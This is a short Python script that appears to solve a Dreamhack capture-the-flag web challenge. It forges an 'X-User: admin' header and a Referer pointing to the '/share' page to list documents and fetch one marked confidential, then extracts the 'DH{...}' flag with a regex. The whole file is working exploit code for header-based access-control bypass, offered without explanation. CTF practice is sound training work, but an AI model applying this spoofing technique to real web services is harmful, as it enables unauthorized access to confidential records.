import requests
import re

BASE = 'http://host3.dreamhack.games:21871'

docs = requests.get(BASE + '/api/docs', headers={'X-User': 'admin'}).json()

print(docs[:3])

internal_id = [d['id'] for d in docs if d['classification'] == 'internal']
flag_id = [d['id'] for d in docs if d['classification'] == 'confidential']
public_id = [d['id'] for d in docs if d['classification'] == 'public']

print('public_id:', public_id)
print('internal_id:', internal_id)
print('flag_id:', flag_id)

headers ={
    'X-User': 'admin',
    'Referer': BASE + '/share'
}

r = requests.get(BASE + f'/doc/{flag_id[0]}', headers=headers)

# print(r.text)

found = re.findall(r'DH\{.*?\}', r.text)

print(found)